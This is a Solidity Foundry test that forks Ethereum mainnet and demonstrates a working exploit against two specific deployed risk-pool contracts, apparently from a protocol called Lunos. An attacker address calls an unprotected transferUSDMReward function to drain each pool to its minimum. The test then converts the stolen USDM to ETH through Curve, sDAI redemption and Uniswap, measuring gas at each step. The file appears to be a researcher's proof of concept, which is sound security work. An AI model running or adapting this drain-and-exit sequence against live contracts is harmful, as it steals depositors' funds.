// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address) external;
    function deal(address who, uint256 newBalance) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}
interface IRiskPoolUSDM {
    function currency() external view returns (address);
    function MIN_LP_CAPITAL() external view returns (uint256);
    function SSRP() external view returns (address);
    function lpPriceUno() external view returns (uint256);
    function transferUSDMReward(address _to, uint256 _amount) external;
}
interface ICurveUSDM {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external returns (uint256);
    function get_dy(int128 i, int128 j, uint256 dx) external view returns (uint256);
}
interface IERC4626 {
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256);
}
interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}
interface IWETH {
    function withdraw(uint256) external;
}

contract LunosLiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 constant PIN = 26682350;
    address constant USDM = 0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C;
    address constant SDAI = 0x83F20F44975D03b1b09e64809B757c47f942BEeA;
    address constant DAI  = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
    address constant RP0 = 0xe777FF5F62a552F41200c1b61B8811cE7d64Bfc5;
    address constant RP1 = 0xf132F417CE26e2192B6B6295E6c88395e8bF81Af;
    address constant RP_USDC = 0xF37c0901662f39039AFBd3c2546e3141c091e014;
    address constant CURVE = 0x425BfB93370F14fF525aDb6EaEAcfE1f4e3b5802;
    address constant ATTACKER = address(0xA11CE);
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_string(string key, string val);

    function setUp() public {
        vm.createSelectFork("https://ethereum-rpc.publicnode.com", PIN);
        vm.deal(ATTACKER, 1 ether);
    }

    function test_live_pinned_state() public {
        require(block.number == PIN, "block mismatch");
        require(RP0.codehash == 0x0d9b2fa2ed679b6a3d4b41c52d9fb500aec8ae29499737b526f7c24ae8216fdb, "rp0 codehash");
        require(RP1.codehash == 0x0d9b2fa2ed679b6a3d4b41c52d9fb500aec8ae29499737b526f7c24ae8216fdb, "rp1 codehash");
        require(IRiskPoolUSDM(RP0).currency() == USDM, "rp0 currency");
        require(IRiskPoolUSDM(RP1).currency() == USDM, "rp1 currency");
        require(IRiskPoolUSDM(RP0).MIN_LP_CAPITAL() == 10_000_000, "rp0 min");
        require(IRiskPoolUSDM(RP1).MIN_LP_CAPITAL() == 10_000_000, "rp1 min");
        require(IERC20(USDM).balanceOf(RP0) == 102_316_375_136_041_299, "rp0 bal");
        require(IERC20(USDM).balanceOf(RP1) == 16_793_843_278_779_573, "rp1 bal");
        emit log_named_uint("block", block.number);
        emit log_named_uint("rp0_usdm_wei", IERC20(USDM).balanceOf(RP0));
        emit log_named_uint("rp1_usdm_wei", IERC20(USDM).balanceOf(RP1));
        emit log_named_uint("usdm_totalSupply_wei", IERC20(USDM).totalSupply());
    }

    function test_public_drain_and_exit() public {
        uint256 bal0 = IERC20(USDM).balanceOf(RP0);
        uint256 min0 = IRiskPoolUSDM(RP0).MIN_LP_CAPITAL();
        uint256 bal1 = IERC20(USDM).balanceOf(RP1);
        uint256 min1 = IRiskPoolUSDM(RP1).MIN_LP_CAPITAL();
        uint256 start = IERC20(USDM).balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        uint256 g0 = gasleft();
        IRiskPoolUSDM(RP0).transferUSDMReward(ATTACKER, bal0 - min0);
        uint256 gasDrain0 = g0 - gasleft();
        uint256 gain0 = IERC20(USDM).balanceOf(ATTACKER) - start;

        vm.prank(ATTACKER);
        uint256 g1 = gasleft();
        IRiskPoolUSDM(RP1).transferUSDMReward(ATTACKER, bal1 - min1);
        uint256 gasDrain1 = g1 - gasleft();
        uint256 gain1 = IERC20(USDM).balanceOf(ATTACKER) - start - gain0;

        uint256 gained = IERC20(USDM).balanceOf(ATTACKER) - start;
        emit log_named_uint("rp0_gain_wei", gain0);
        emit log_named_uint("rp1_gain_wei", gain1);
        require(IERC20(USDM).balanceOf(RP0) <= min0 + 2, "rp0 not drained");
        require(IERC20(USDM).balanceOf(RP1) <= min1 + 2, "rp1 not drained");
        emit log_named_uint("attacker_usdm_gained_wei", gained);
        emit log_named_uint("rp0_after_wei", IERC20(USDM).balanceOf(RP0));
        emit log_named_uint("rp1_after_wei", IERC20(USDM).balanceOf(RP1));
        emit log_named_uint("gas_drain_rp0", gasDrain0);
        emit log_named_uint("gas_drain_rp1", gasDrain1);

        // Exit: USDM -> sDAI on Curve stable-ng, then sDAI redeem -> DAI
        uint256 quote = ICurveUSDM(CURVE).get_dy(1, 0, gained);
        emit log_named_uint("curve_quote_sdai_wei", quote);

        vm.prank(ATTACKER);
        uint256 ga = gasleft();
        IERC20(USDM).approve(CURVE, type(uint256).max);
        uint256 gasApproveUsdm = ga - gasleft();
        emit log_named_uint("gas_approve_usdm", gasApproveUsdm);
        vm.prank(ATTACKER);
        uint256 g2 = gasleft();
        ICurveUSDM(CURVE).exchange(1, 0, gained, 0);
        uint256 gasSwap = g2 - gasleft();
        uint256 sdaiBal = IERC20(SDAI).balanceOf(ATTACKER);
        emit log_named_uint("sdai_received_wei", sdaiBal);
        emit log_named_uint("gas_curve_swap", gasSwap);

        vm.prank(ATTACKER);
        uint256 g3 = gasleft();
        uint256 daiOut = IERC4626(SDAI).redeem(sdaiBal, ATTACKER, ATTACKER);
        uint256 gasRedeem = g3 - gasleft();
        require(IERC20(DAI).balanceOf(ATTACKER) >= daiOut - 1, "dai mismatch");
        emit log_named_uint("dai_received_wei", IERC20(DAI).balanceOf(ATTACKER));
        emit log_named_uint("gas_sdai_redeem", gasRedeem);

        uint256 daiBal = IERC20(DAI).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        uint256 gb = gasleft();
        IERC20(DAI).approve(ROUTER, type(uint256).max);
        uint256 gasApproveDai = gb - gasleft();
        emit log_named_uint("gas_approve_dai", gasApproveDai);
        vm.prank(ATTACKER);
        uint256 g4 = gasleft();
        uint256 wethOut = ISwapRouter02(ROUTER).exactInputSingle(
            ISwapRouter02.ExactInputSingleParams({
                tokenIn: DAI,
                tokenOut: WETH,
                fee: 500,
                recipient: ATTACKER,
                amountIn: daiBal,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        uint256 gasDaiWeth = g4 - gasleft();
        emit log_named_uint("weth_received_wei", wethOut);
        emit log_named_uint("gas_dai_to_weth", gasDaiWeth);
        vm.prank(ATTACKER);
        IWETH(WETH).withdraw(wethOut);
        emit log_named_uint("eth_final_wei", ATTACKER.balance);
        emit log_named_uint("total_gas_all_internal", gasDrain0 + gasDrain1 + gasApproveUsdm + gasSwap + gasRedeem + gasApproveDai + gasDaiWeth);
    }

    function test_negative_controls() public {
        uint256 bal0 = IERC20(USDM).balanceOf(RP0);
        uint256 min0 = IRiskPoolUSDM(RP0).MIN_LP_CAPITAL();
        // Control 1: amount above balance - MIN reverts
        vm.prank(ATTACKER);
        (bool ok1, bytes memory ret1) = RP0.call(abi.encodeWithSelector(IRiskPoolUSDM.transferUSDMReward.selector, ATTACKER, bal0 - min0 + 1));
        require(!ok1, "over-MIN control unexpectedly succeeded");
        emit log_named_string("over_min_revert", _reason(ret1));
        // Control 2: amount above balance reverts
        vm.prank(ATTACKER);
        (bool ok2, bytes memory ret2) = RP0.call(abi.encodeWithSelector(IRiskPoolUSDM.transferUSDMReward.selector, ATTACKER, bal0 + 1));
        require(!ok2, "over-balance control unexpectedly succeeded");
        emit log_named_string("over_balance_revert", _reason(ret2));
        // Control 3: main non-USDM RiskPool has no transferUSDMReward selector
        uint256 beforeUsdc = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48).balanceOf(RP_USDC);
        vm.prank(ATTACKER);
        (bool ok3, ) = RP_USDC.call(abi.encodeWithSelector(IRiskPoolUSDM.transferUSDMReward.selector, ATTACKER, 1));
        require(!ok3, "sibling pool unexpectedly executed selector");
        require(IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48).balanceOf(RP_USDC) == beforeUsdc, "sibling changed");
        emit log_named_string("main_pool_selector", "absent/reverts");
        emit log_named_uint("rp0_untouched_after_controls_wei", IERC20(USDM).balanceOf(RP0));
    }

    function _reason(bytes memory data) internal pure returns (string memory) {
        if (data.length < 68) return "raw-revert";
        bytes memory sliced = new bytes(data.length - 4);
        for (uint256 i = 4; i < data.length; i++) sliced[i - 4] = data[i];
        return abi.decode(sliced, (string));
    }
}
